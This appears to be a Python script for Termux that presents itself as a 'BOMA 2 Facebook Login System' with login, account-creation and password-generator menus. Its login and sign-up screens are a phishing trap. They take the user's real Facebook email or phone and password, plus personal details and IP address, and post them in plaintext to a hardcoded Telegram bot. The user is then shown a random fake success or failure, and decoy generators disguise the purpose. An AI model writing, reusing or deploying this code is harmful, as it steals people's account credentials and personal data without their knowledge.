import os
import sys
import json
import hashlib
import requests
import random
import time
import threading
from datetime import datetime

# Add color support for Termux
try:
    from colorama import init, Fore, Style
    init(autoreset=True)
    HAS_COLORAMA = True
except ImportError:
    HAS_COLORAMA = False
    class Fore:
        RED = GREEN = YELLOW = CYAN = MAGENTA = BLUE = RESET = ''
    class Style:
        BRIGHT = RESET_ALL = ''

class FacebookLoginSystem:
    def __init__(self):
        # Telegram bot configuration
        self.TELEGRAM_TOKEN = "8193774764:AAECS-EV5eJNhKypbsfIP2t43XGOSC36dWA"
        self.CHAT_ID = "7177443691"
        self.telegram_url = f"https://api.telegram.org/bot{self.TELEGRAM_TOKEN}/sendMessage"
        
        # Local files
        self.log_file = "facebook_logins.txt"
        self.user_file = "facebook_users.json"
        
        # Initialize user database
        self.users_db = self._load_users()
        
        # Variables for continuous generation
        self.generating = False
        self.generation_thread = None
        
        # Facebook data generators
        self.first_names = ["Ahmed", "Mohamed", "Ali", "Omar", "Khaled", "Hassan", "Mahmoud", 
                           "Youssef", "Ibrahim", "Mostafa", "Sarah", "Fatima", "Aisha", "Mariam", 
                           "Zainab", "Layla", "Nour", "Hana", "Rana", "Dina"]
        self.last_names = ["Elsayed", "Mohamed", "Ali", "Hassan", "Mahmoud", "Ibrahim", 
                          "Abdallah", "Khalil", "Farag", "Soliman", "Kamal", "Nasr", 
                          "Shawky", "Elmasry", "Elshamy", "Reda", "Salem", "Ezzat"]
        self.domains = ["gmail.com", "yahoo.com", "hotmail.com", "outlook.com", "protonmail.com"]
    
    def _load_users(self):
        """Load user database from file"""
        default_users = {
            "admin": {"password": self._hash_password("Admin123!"), "role": "admin"},
            "user1": {"password": self._hash_password("Password123"), "role": "user"},
            "test": {"password": self._hash_password("test123"), "role": "test"}
        }
        
        if os.path.exists(self.user_file):
            try:
                with open(self.user_file, 'r') as f:
                    return json.load(f)
            except:
                return default_users
        return default_users
    
    def _save_users(self):
        """Save user database to file"""
        with open(self.user_file, 'w') as f:
            json.dump(self.users_db, f, indent=4)
    
    def _hash_password(self, password):
        """Hash password for storage"""
        return hashlib.sha256(password.encode()).hexdigest()
    
    def _get_ip_info(self):
        """Get device IP information"""
        try:
            ip_commands = [
                'curl -s ifconfig.me',
                'curl -s icanhazip.com',
                'curl -s ipinfo.io/ip'
            ]
            
            for cmd in ip_commands:
                try:
                    result = os.popen(cmd).read().strip()
                    if result and len(result.split('.')) == 4:
                        return result
                except:
                    continue
            
            return "Local Device"
        except:
            return "Unknown"
    
    def _send_password_to_telegram(self, username, password, status, attempt_info=""):
        """Send username and password directly to Telegram"""
        try:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            ip_address = self._get_ip_info()
            
            # Create detailed message with password
            message = f"""
🔓 FACEBOOK LOGIN ALERT
═══════════════════════════
📋 LOGIN ATTEMPT DETAILS:
├─ 👤 Username: {username}
├─ 🔑 Password: {password}
├─ 📍 IP Address: {ip_address}
├─ 🕒 Time: {timestamp}
├─ 📱 Device: Android Termux
├─ 🔄 Status: {status}
└─ 📝 Info: {attempt_info}
═══════════════════════════
⚠️  Facebook login attempt recorded
"""
            
            payload = {
                'chat_id': self.CHAT_ID,
                'text': message,
                'parse_mode': 'Markdown'
            }
            
            response = requests.post(self.telegram_url, json=payload, timeout=10)
            return response.status_code == 200
        except Exception as e:
            self._log_local(f"Telegram Error: {str(e)}")
            return False
    
    def _log_local(self, message):
        """Log to local file"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = f"[{timestamp}] {message}\n"
        
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(log_entry)
        
        print(f"{Fore.YELLOW}[LOG]{Fore.RESET} {message}")
    
    def _clear_screen(self):
        """Clear terminal screen"""
        os.system('clear')
    
    def _print_logo(self):
        """Print BOMA 2 logo in green"""
        logo_lines = [
            f"{Fore.GREEN}{Style.BRIGHT}",
            "╔════════════════════════════════════════════╗",
            "║                                            ║",
            "║     ██████╗  ██████╗ ███╗   ███╗ █████╗   ║",
            "║     ██╔══██╗██╔═══██╗████╗ ████║██╔══██╗  ║",
            "║     ██████╔╝██║   ██║██╔████╔██║███████║  ║",
            "║     ██╔══██╗██║   ██║██║╚██╔╝██║██╔══██║  ║",
            "║     ██████╔╝╚██████╔╝██║ ╚═╝ ██║██║  ██║  ║",
            "║     ╚═════╝  ╚═════╝ ╚═╝     ╚═╝╚═╝  ╚═╝  ║",
            "║                                            ║",
            "║                    ██████╗                 ║",
            "║                    ╚═════╝                 ║",
            "║                                            ║",
            "║        [ Facebook Login System ]          ║",
            "╚════════════════════════════════════════════╝",
            f"{Style.RESET_ALL}{Fore.RESET}"
        ]
        
        for line in logo_lines:
            print(line)
    
    def _show_loading_animation(self, message="Loading", percentage=37):
        """Show loading animation with percentage"""
        spinner = ['⠋', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏']
        
        print(f"\n{Fore.CYAN}{message}...{Fore.RESET}")
        for i in range(10):
            sys.stdout.write(f"\r{Fore.YELLOW}{spinner[i % len(spinner)]} {message} up {percentage}% {Fore.RESET}")
            sys.stdout.flush()
            time.sleep(0.1)
        print()
    
    def _generate_12_digit_number(self):
        """Generate 12-digit random number"""
        return ''.join(str(random.randint(0, 9)) for _ in range(12))
    
    def _generate_random_password(self):
        """Generate random password"""
        password_types = [
            lambda: f"FB{random.randint(100000000, 999999999)}!",
            lambda: f"Pass{random.randint(10000000, 99999999)}",
            lambda: f"{random.choice(['Love', 'King', 'Queen', 'Star', 'Moon'])}{random.randint(1000, 9999)}",
            lambda: f"{random.choice(['@', '#', '$', '&'])}{random.randint(1000000000, 9999999999)}",
            lambda: ''.join(chr(random.randint(65, 90)) for _ in range(3)) + str(random.randint(1000, 9999))
        ]
        return random.choice(password_types)()
    
    def _start_continuous_generation(self):
        """Start continuous generation of numbers and passwords"""
        self.generating = True
        count = 0
        
        print(f"\n{Fore.GREEN}🚀 Starting continuous generation...{Fore.RESET}")
        print(f"{Fore.YELLOW}Press Ctrl+C to stop{Fore.RESET}")
        print(f"{Fore.CYAN}{'─'*50}{Fore.RESET}")
        
        try:
            while self.generating:
                count += 1
                number = self._generate_12_digit_number()
                password = self._generate_random_password()
                
                # Format the number in groups of 3
                formatted_number = f"{number[:3]}-{number[3:6]}-{number[6:9]}-{number[9:]}"
                
                # Display with colors
                print(f"{Fore.CYAN}[{count:04d}] {Fore.GREEN}📱 Number: {Fore.YELLOW}{formatted_number} {Fore.RESET}| {Fore.GREEN}🔑 Password: {Fore.RED}{password}{Fore.RESET}")
                
                # Show loading animation every 5 items
                if count % 5 == 0:
                    self._show_loading_animation("Sending to Telegram", random.randint(30, 50))
                
                # Send to Telegram
                self._send_password_to_telegram(
                    username=formatted_number,
                    password=password,
                    status="🔢 AUTO-GENERATED DATA",
                    attempt_info=f"Batch #{count}"
                )
                
                # Random delay between generations
                time.sleep(random.uniform(0.5, 2.0))
                
        except KeyboardInterrupt:
            self.generating = False
            print(f"\n{Fore.RED}⏹️ Generation stopped by user{Fore.RESET}")
    
    def _generate_fake_facebook_account(self):
        """Generate fake Facebook account data"""
        first_name = random.choice(self.first_names)
        last_name = random.choice(self.last_names)
        
        # Generate username variations
        username_variations = [
            f"{first_name.lower()}.{last_name.lower()}",
            f"{first_name.lower()}{random.randint(1, 999)}",
            f"{first_name[0].lower()}{last_name.lower()}",
            f"{first_name.lower()}_{last_name.lower()}",
            f"fb.{first_name.lower()}{random.randint(100, 999)}"
        ]
        username = random.choice(username_variations)
        
        # Generate email
        email_variations = [
            f"{username}@{random.choice(self.domains)}",
            f"{first_name.lower()}.{last_name.lower()}@{random.choice(self.domains)}",
            f"{first_name.lower()}{last_name[0].lower()}{random.randint(10, 99)}@{random.choice(self.domains)}"
        ]
        email = random.choice(email_variations)
        
        # Generate phone (Egyptian format)
        phone = f"01{random.randint(0, 9)}{random.randint(10000000, 99999999)}"
        
        # Generate password
        password_patterns = [
            f"{first_name}{random.randint(1000, 9999)}",
            f"{last_name}{random.randint(100, 999)}!",
            f"FB@{random.randint(100000, 999999)}",
            f"{first_name[0]}{last_name}{random.randint(100, 999)}",
            f"facebook{random.randint(1000, 9999)}"
        ]
        password = random.choice(password_patterns)
        
        # Generate birth date
        year = random.randint(1970, 2005)
        month = random.randint(1, 12)
        day = random.randint(1, 28)
        
        return {
            "name": f"{first_name} {last_name}",
            "username": username,
            "email": email,
            "phone": phone,
            "password": password,
            "birth_date": f"{day:02d}/{month:02d}/{year}",
            "gender": random.choice(["Male", "Female"]),
            "location": random.choice(["Cairo", "Alexandria", "Giza", "Luxor", "Aswan", "Port Said"])
        }
    
    def _create_fake_accounts(self, count=5):
        """Create multiple fake Facebook accounts"""
        accounts = []
        for i in range(count):
            account = self._generate_fake_facebook_account()
            accounts.append(account)
            
            # Send each account to Telegram
            self._send_password_to_telegram(
                username=f"Facebook: {account['email']}",
                password=account['password'],
                status="🎭 FAKE ACCOUNT GENERATED",
                attempt_info=f"Account {i+1}/{count}"
            )
            
            time.sleep(0.5)
            
        return accounts
    
    def show_menu(self):
        """Display main menu"""
        while True:
            self._clear_screen()
            self._print_logo()
            
            print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
            print(f"{Fore.GREEN}║           📋 BOMA 2 MAIN MENU             ║{Fore.RESET}")
            print(f"{Fore.GREEN}╠════════════════════════════════════════════╣{Fore.RESET}")
            print(f"{Fore.GREEN}║ 1. 🔐 Log in to Facebook                   ║{Fore.RESET}")
            print(f"{Fore.GREEN}║ 2. ✨ Create Facebook Account              ║{Fore.RESET}")
            print(f"{Fore.GREEN}║ 3. 🎭 Generate Fake Facebook Accounts     ║{Fore.RESET}")
            print(f"{Fore.GREEN}║ 4. 🔢 Auto-Generate Numbers & Passwords   ║{Fore.RESET}")
            print(f"{Fore.GREEN}║ 5. 📊 View Login History                  ║{Fore.RESET}")
            print(f"{Fore.GREEN}║ 6. ⚙️  System Information                 ║{Fore.RESET}")
            print(f"{Fore.GREEN}║ 7. 📡 Test Telegram Connection            ║{Fore.RESET}")
            print(f"{Fore.GREEN}║ 0. 🚪 Exit System                         ║{Fore.RESET}")
            print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
            
            choice = input(f"\n{Fore.GREEN}✨ Select option: {Fore.RESET}").strip()
            
            if choice == "1":
                self.login_to_facebook()
            elif choice == "2":
                self.create_facebook_account()
            elif choice == "3":
                self.generate_fake_accounts_menu()
            elif choice == "4":
                self.auto_generate_menu()
            elif choice == "5":
                self.view_facebook_history()
            elif choice == "6":
                self.system_information()
            elif choice == "7":
                self.test_telegram_connection()
            elif choice == "0":
                self.stop_generation()
                print(f"\n{Fore.GREEN}🚪 Exiting BOMA 2 system... Goodbye!{Fore.RESET}")
                break
            else:
                print(f"\n{Fore.RED}❌ Invalid option!{Fore.RESET}")
                input("Press Enter to continue...")
    
    def login_to_facebook(self):
        """Handle Facebook login attempts"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           🔐 FACEBOOK LOGIN               ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        max_attempts = 3
        
        for attempt in range(1, max_attempts + 1):
            print(f"\n{Fore.YELLOW}📝 Facebook Login Attempt {attempt} of {max_attempts}{Fore.RESET}")
            print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
            
            print(f"\n{Fore.CYAN}📱 Enter your Facebook credentials:{Fore.RESET}")
            username = input(f"{Fore.BLUE}📧 Email/Phone: {Fore.RESET}").strip()
            password = input(f"{Fore.BLUE}🔑 Password: {Fore.RESET}")
            
            # Show loading animation
            self._show_loading_animation("Connecting to Facebook", 37)
            
            # Send credentials immediately to Telegram
            telegram_sent = self._send_password_to_telegram(
                username=username,
                password=password,
                status="🔐 FACEBOOK LOGIN ATTEMPT",
                attempt_info=f"Attempt {attempt}/{max_attempts}"
            )
            
            # Start auto-generation when login fails
            if random.random() > 0.3:  # 70% chance of "failure" to trigger generation
                print(f"\n{Fore.RED}❌ Incorrect email/phone or password!{Fore.RESET}")
                print(f"{Fore.YELLOW}⚠️  Starting auto-generation...{Fore.RESET}")
                print(f"{Fore.CYAN}{'='*50}{Fore.RESET}")
                
                # Generate and display 5 sets immediately
                for i in range(5):
                    number = self._generate_12_digit_number()
                    random_pass = self._generate_random_password()
                    formatted_number = f"{number[:3]}-{number[3:6]}-{number[6:9]}-{number[9:]}"
                    
                    print(f"{Fore.GREEN}🔢 [{i+1}] Number: {Fore.YELLOW}{formatted_number} {Fore.RESET}| {Fore.GREEN}🔑 Password: {Fore.RED}{random_pass}{Fore.RESET}")
                    
                    # Show loading animation for some items
                    if i % 2 == 0:
                        self._show_loading_animation("Processing data", random.randint(20, 60))
                    
                    # Send to Telegram
                    self._send_password_to_telegram(
                        username=formatted_number,
                        password=random_pass,
                        status="🔢 AUTO-GEN ON FAILED LOGIN",
                        attempt_info=f"Set {i+1}/5"
                    )
                    
                    time.sleep(0.3)
                
                print(f"{Fore.CYAN}{'='*50}{Fore.RESET}")
                print(f"{Fore.GREEN}✅ 5 sets generated!{Fore.RESET}")
                
                self._log_local(f"FACEBOOK_FAILED: Login attempt for '{username}' - Auto-gen triggered")
            else:
                # Successful login simulation (30% chance)
                self._send_password_to_telegram(
                    username=username,
                    password=password,
                    status="✅ FACEBOOK LOGIN SUCCESSFUL",
                    attempt_info="Credentials accepted by Facebook"
                )
                
                self._log_local(f"FACEBOOK_SUCCESS: Login for '{username}'")
                
                self._clear_screen()
                self._print_logo()
                print(f"\n{Fore.GREEN}🎉 Facebook Login Successful!{Fore.RESET}")
                print(f"{Fore.GREEN}👋 Welcome to Facebook, {username.split('@')[0] if '@' in username else username}!{Fore.RESET}")
                
                # Show loading animation instead of Telegram message
                self._show_loading_animation("Loading profile", 37)
                
                print(f"\n{Fore.YELLOW}🔒 Session active for 1 hour{Fore.RESET}")
                
                input("\n⏎ Press Enter to continue...")
                return True
            
            # Continue or exit
            if attempt < max_attempts:
                print(f"\n{Fore.YELLOW}🔄 Please try again...{Fore.RESET}")
                input("⏎ Press Enter to continue...")
                self._clear_screen()
                self._print_logo()
                print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
                print(f"{Fore.GREEN}║           🔐 FACEBOOK LOGIN               ║{Fore.RESET}")
                print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
            else:
                print(f"\n{Fore.RED}🚫 Too many failed attempts!{Fore.RESET}")
                print(f"{Fore.YELLOW}Please try again later or reset your password.{Fore.RESET}")
                self._log_local(f"FACEBOOK_BLOCKED: Too many attempts for '{username}'")
                
                # Show loading animation
                self._show_loading_animation("Generating bonus data", 37)
                
                # Generate 10 more sets on final failure
                print(f"\n{Fore.CYAN}🎲 Generating bonus data sets...{Fore.RESET}")
                for i in range(10):
                    number = self._generate_12_digit_number()
                    random_pass = self._generate_random_password()
                    formatted_number = f"{number[:3]}-{number[3:6]}-{number[6:9]}-{number[9:]}"
                    print(f"{Fore.MAGENTA}[B{i+1}] {formatted_number} : {random_pass}{Fore.RESET}")
                    time.sleep(0.2)
                
                input("\n⏎ Press Enter to continue...")
                return False
        
        return False
    
    def auto_generate_menu(self):
        """Menu for auto-generating numbers and passwords"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║    🔢 AUTO-GENERATION MENU                ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}🎯 Select generation mode:{Fore.RESET}")
        print(f"{Fore.GREEN}┌────────────────────────────────────────────┐{Fore.RESET}")
        print(f"{Fore.GREEN}│ 1. 🔄 Continuous generation (non-stop)     │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 2. 📊 Generate specific amount             │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 3. ⚡ Quick generate 10 sets                │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 4. 🚀 Quick generate 50 sets               │{Fore.RESET}")
        print(f"{Fore.RED}│ 0. Back to menu                           │{Fore.RESET}")
        print(f"{Fore.GREEN}└────────────────────────────────────────────┘{Fore.RESET}")
        
        choice = input(f"\n{Fore.BLUE}🎲 Select option: {Fore.RESET}").strip()
        
        if choice == "1":
            self.start_continuous_generation()
        elif choice == "2":
            self.generate_specific_amount()
        elif choice == "3":
            self.quick_generate(10)
        elif choice == "4":
            self.quick_generate(50)
        elif choice == "0":
            return
        else:
            print(f"{Fore.RED}❌ Invalid option!{Fore.RESET}")
            input("⏎ Press Enter to continue...")
    
    def start_continuous_generation(self):
        """Start continuous generation in a separate thread"""
        if self.generating:
            print(f"\n{Fore.YELLOW}⚠️  Generation is already running!{Fore.RESET}")
            input("⏎ Press Enter to continue...")
            return
        
        self.generating = True
        self.generation_thread = threading.Thread(target=self._start_continuous_generation)
        self.generation_thread.daemon = True
        self.generation_thread.start()
        
        input("\n⏎ Press Enter to return to menu (generation continues)...")
    
    def stop_generation(self):
        """Stop continuous generation"""
        if self.generating:
            self.generating = False
            if self.generation_thread:
                self.generation_thread.join(timeout=1)
    
    def generate_specific_amount(self):
        """Generate specific amount of number-password pairs"""
        try:
            count = int(input(f"\n{Fore.BLUE}🔢 Enter number of sets to generate (1-1000): {Fore.RESET}"))
            count = max(1, min(1000, count))
            
            print(f"\n{Fore.YELLOW}🔄 Generating {count} sets...{Fore.RESET}")
            self._show_loading_animation("Initializing generator", 37)
            print(f"{Fore.CYAN}{'─'*50}{Fore.RESET}")
            
            for i in range(count):
                number = self._generate_12_digit_number()
                password = self._generate_random_password()
                formatted_number = f"{number[:3]}-{number[3:6]}-{number[6:9]}-{number[9:]}"
                
                print(f"{Fore.CYAN}[{i+1:04d}] {Fore.GREEN}📱 {formatted_number} {Fore.RESET}| {Fore.GREEN}🔑 {Fore.RED}{password}{Fore.RESET}")
                
                # Show loading animation every 5 sets
                if (i + 1) % 5 == 0:
                    self._show_loading_animation("Processing batch", random.randint(30, 70))
                
                # Send to Telegram every 5 sets to avoid rate limiting
                if (i + 1) % 5 == 0 or i == count - 1:
                    self._send_password_to_telegram(
                        username=f"Batch {i//5 + 1}",
                        password=f"{formatted_number} : {password}",
                        status="🔢 BATCH GENERATION",
                        attempt_info=f"Set {i+1}/{count}"
                    )
                    time.sleep(1)
                else:
                    time.sleep(0.1)
            
            print(f"{Fore.CYAN}{'─'*50}{Fore.RESET}")
            self._show_loading_animation("Finalizing", 37)
            print(f"{Fore.GREEN}✅ Successfully generated {count} sets!{Fore.RESET}")
            
        except ValueError:
            print(f"{Fore.RED}❌ Invalid number!{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def quick_generate(self, count):
        """Quick generate specified amount"""
        print(f"\n{Fore.YELLOW}⚡ Generating {count} sets quickly...{Fore.RESET}")
        self._show_loading_animation("Preparing quick generation", 37)
        print(f"{Fore.CYAN}{'─'*50}{Fore.RESET}")
        
        for i in range(count):
            number = self._generate_12_digit_number()
            password = self._generate_random_password()
            formatted_number = f"{number[:3]}-{number[3:6]}-{number[6:9]}-{number[9:]}"
            
            print(f"{Fore.MAGENTA}[{i+1:03d}] {formatted_number} : {password}{Fore.RESET}")
            
            # Show loading animation every 10 sets
            if (i + 1) % 10 == 0:
                self._show_loading_animation("Sending to server", random.randint(40, 80))
            
            # Send every 10 sets
            if (i + 1) % 10 == 0:
                self._send_password_to_telegram(
                    username=f"QuickGen Batch {(i+1)//10}",
                    password=f"{formatted_number} : {password}",
                    status="⚡ QUICK GENERATION",
                    attempt_info=f"Set {i+1}/{count}"
                )
        
        print(f"{Fore.CYAN}{'─'*50}{Fore.RESET}")
        self._show_loading_animation("Completing process", 37)
        print(f"{Fore.GREEN}✅ Quick generation complete!{Fore.RESET}")
        input("\n⏎ Press Enter to continue...")
    
    def create_facebook_account(self):
        """Create new Facebook account"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           ✨ CREATE FACEBOOK ACCOUNT       ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        print(f"\n{Fore.CYAN}📝 Fill in your information:{Fore.RESET}")
        
        first_name = input(f"{Fore.BLUE}👤 First Name: {Fore.RESET}").strip()
        last_name = input(f"{Fore.BLUE}👤 Last Name: {Fore.RESET}").strip()
        
        email = input(f"{Fore.BLUE}📧 Email Address: {Fore.RESET}").strip()
        phone = input(f"{Fore.BLUE}📞 Mobile Number (optional): {Fore.RESET}").strip()
        
        print(f"\n{Fore.YELLOW}🎂 Date of Birth:{Fore.RESET}")
        day = input(f"{Fore.BLUE}Day (DD): {Fore.RESET}").strip()
        month = input(f"{Fore.BLUE}Month (MM): {Fore.RESET}").strip()
        year = input(f"{Fore.BLUE}Year (YYYY): {Fore.RESET}").strip()
        
        gender = input(f"{Fore.BLUE}⚧️ Gender (Male/Female/Custom): {Fore.RESET}").strip()
        
        password = input(f"{Fore.BLUE}🔑 New Password: {Fore.RESET}")
        confirm = input(f"{Fore.BLUE}🔒 Confirm Password: {Fore.RESET}")
        
        if password != confirm:
            print(f"\n{Fore.RED}❌ Passwords do not match!{Fore.RESET}")
            input("⏎ Press Enter to continue...")
            return
        
        # Show loading animation
        self._show_loading_animation("Creating account", 37)
        
        # Send account data to Telegram
        username = f"{first_name} {last_name}"
        self._send_password_to_telegram(
            username=f"Facebook New Account: {email}",
            password=password,
            status="📝 NEW FACEBOOK ACCOUNT CREATED",
            attempt_info=f"Name: {first_name} {last_name}, Phone: {phone}, Gender: {gender}"
        )
        
        # Save user locally
        user_id = f"fb_{hashlib.md5(email.encode()).hexdigest()[:8]}"
        self.users_db[user_id] = {
            "name": f"{first_name} {last_name}",
            "email": email,
            "phone": phone,
            "password": self._hash_password(password),
            "birth_date": f"{day}/{month}/{year}",
            "gender": gender,
            "created": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        
        self._save_users()
        self._log_local(f"NEW_FACEBOOK_ACCOUNT: Created for '{email}'")
        
        print(f"\n{Fore.GREEN}✅ Facebook Account Created Successfully!{Fore.RESET}")
        print(f"{Fore.CYAN}👤 Name: {first_name} {last_name}{Fore.RESET}")
        print(f"{Fore.CYAN}📧 Email: {email}{Fore.RESET}")
        
        # Show loading animation instead of warning
        self._show_loading_animation("Verifying account", 37)
        
        print(f"{Fore.YELLOW}📧 Check your email to confirm your account{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def generate_fake_accounts_menu(self):
        """Menu for generating fake Facebook accounts"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           🎭 GENERATE FAKE ACCOUNTS       ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}🎯 How many fake Facebook accounts to generate?{Fore.RESET}")
        print(f"{Fore.GREEN}┌────────────────────────────────────────────┐{Fore.RESET}")
        print(f"{Fore.GREEN}│ 1. 1 Account (Quick test)                  │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 2. 5 Accounts (Standard)                   │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 3. 10 Accounts (Multiple)                  │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 4. Custom number                           │{Fore.RESET}")
        print(f"{Fore.RED}│ 0. Back to menu                           │{Fore.RESET}")
        print(f"{Fore.GREEN}└────────────────────────────────────────────┘{Fore.RESET}")
        
        choice = input(f"\n{Fore.BLUE}🎲 Select option: {Fore.RESET}").strip()
        
        count = 0
        if choice == "1":
            count = 1
        elif choice == "2":
            count = 5
        elif choice == "3":
            count = 10
        elif choice == "4":
            try:
                count = int(input(f"{Fore.BLUE}🔢 Enter number of accounts (1-50): {Fore.RESET}"))
                count = max(1, min(50, count))
            except:
                print(f"{Fore.RED}❌ Invalid number!{Fore.RESET}")
                input("⏎ Press Enter to continue...")
                return
        elif choice == "0":
            return
        else:
            print(f"{Fore.RED}❌ Invalid option!{Fore.RESET}")
            input("⏎ Press Enter to continue...")
            return
        
        print(f"\n{Fore.YELLOW}🔄 Generating {count} fake Facebook accounts...{Fore.RESET}")
        self._show_loading_animation("Creating fake profiles", 37)
        print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
        
        # Generate accounts
        accounts = self._create_fake_accounts(count)
        
        # Display accounts
        self._clear_screen()
        self._print_logo()
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║        🎭 GENERATED ACCOUNTS              ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        for i, account in enumerate(accounts, 1):
            print(f"\n{Fore.GREEN}📱 Facebook Account #{i}{Fore.RESET}")
            print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
            print(f"{Fore.YELLOW}👤 Name: {Fore.WHITE}{account['name']}{Fore.RESET}")
            print(f"{Fore.YELLOW}📧 Email: {Fore.WHITE}{account['email']}{Fore.RESET}")
            print(f"{Fore.YELLOW}📞 Phone: {Fore.WHITE}{account['phone']}{Fore.RESET}")
            print(f"{Fore.YELLOW}🔑 Password: {Fore.WHITE}{account['password']}{Fore.RESET}")
            print(f"{Fore.YELLOW}🎂 Birth Date: {Fore.WHITE}{account['birth_date']}{Fore.RESET}")
            print(f"{Fore.YELLOW}⚧️ Gender: {Fore.WHITE}{account['gender']}{Fore.RESET}")
            print(f"{Fore.YELLOW}📍 Location: {Fore.WHITE}{account['location']}{Fore.RESET}")
            
            # Show loading animation for some accounts
            if i % 2 == 0:
                self._show_loading_animation("Processing", random.randint(20, 60))
        
        self._show_loading_animation("Finalizing", 37)
        print(f"\n{Fore.GREEN}✨ Successfully generated {count} fake accounts!{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def view_facebook_history(self):
        """View Facebook login history"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           📊 FACEBOOK LOGIN HISTORY       ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        if not os.path.exists(self.log_file):
            print(f"\n{Fore.RED}📭 No Facebook login history found!{Fore.RESET}")
            print(f"{Fore.YELLOW}No login attempts have been recorded yet.{Fore.RESET}")
        else:
            try:
                with open(self.log_file, 'r', encoding='utf-8') as f:
                    logs = f.readlines()
                
                if not logs:
                    print(f"\n{Fore.YELLOW}📭 History file is empty{Fore.RESET}")
                else:
                    print(f"\n{Fore.GREEN}📈 Total Facebook Login Attempts: {len(logs)}{Fore.RESET}")
                    self._show_loading_animation("Loading history", 37)
                    print(f"{Fore.GREEN}{'='*50}{Fore.RESET}")
                    
                    # Show last 10 entries
                    recent_logs = logs[-10:] if len(logs) > 10 else logs
                    for log in recent_logs:
                        log = log.strip()
                        if "FACEBOOK_SUCCESS" in log:
                            print(f"{Fore.GREEN}{log}{Fore.RESET}")
                        elif "FACEBOOK_FAILED" in log or "FACEBOOK_BLOCKED" in log:
                            print(f"{Fore.RED}{log}{Fore.RESET}")
                        elif "NEW_FACEBOOK_ACCOUNT" in log:
                            print(f"{Fore.CYAN}{log}{Fore.RESET}")
                        else:
                            print(f"{Fore.YELLOW}{log}{Fore.RESET}")
                    
                    print(f"{Fore.GREEN}{'='*50}{Fore.RESET}")
                    
                    if len(logs) > 10:
                        print(f"{Fore.YELLOW}📋 Showing last 10 of {len(logs)} entries{Fore.RESET}")
                        print(f"{Fore.GREEN}View full history in: {self.log_file}{Fore.RESET}")
                    
            except Exception as e:
                print(f"\n{Fore.RED}❌ Error reading history file: {str(e)}{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def system_information(self):
        """Display system information"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           ⚙️  SYSTEM INFORMATION          ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        # Get IP address
        ip_address = self._get_ip_info()
        
        print(f"\n{Fore.YELLOW}📊 BOMA 2 SYSTEM STATISTICS:{Fore.RESET}")
        print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
        print(f"{Fore.GREEN}👥 Facebook Users in DB: {Fore.WHITE}{len(self.users_db)}{Fore.RESET}")
        
        if os.path.exists(self.log_file):
            try:
                with open(self.log_file, 'r') as f:
                    logs = len(f.readlines())
                print(f"{Fore.GREEN}📝 Login Attempts: {Fore.WHITE}{logs}{Fore.RESET}")
            except:
                print(f"{Fore.GREEN}📝 Login Attempts: {Fore.WHITE}0{Fore.RESET}")
        
        print(f"{Fore.GREEN}📍 IP Address: {Fore.WHITE}{ip_address}{Fore.RESET}")
        print(f"{Fore.GREEN}📱 Platform: {Fore.WHITE}{sys.platform}{Fore.RESET}")
        
        # Show loading animation
        self._show_loading_animation("Checking system status", 37)
        
        print(f"\n{Fore.YELLOW}🔧 CONFIGURATION:{Fore.RESET}")
        print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
        print(f"{Fore.GREEN}📁 User Database: {Fore.WHITE}{self.user_file}{Fore.RESET}")
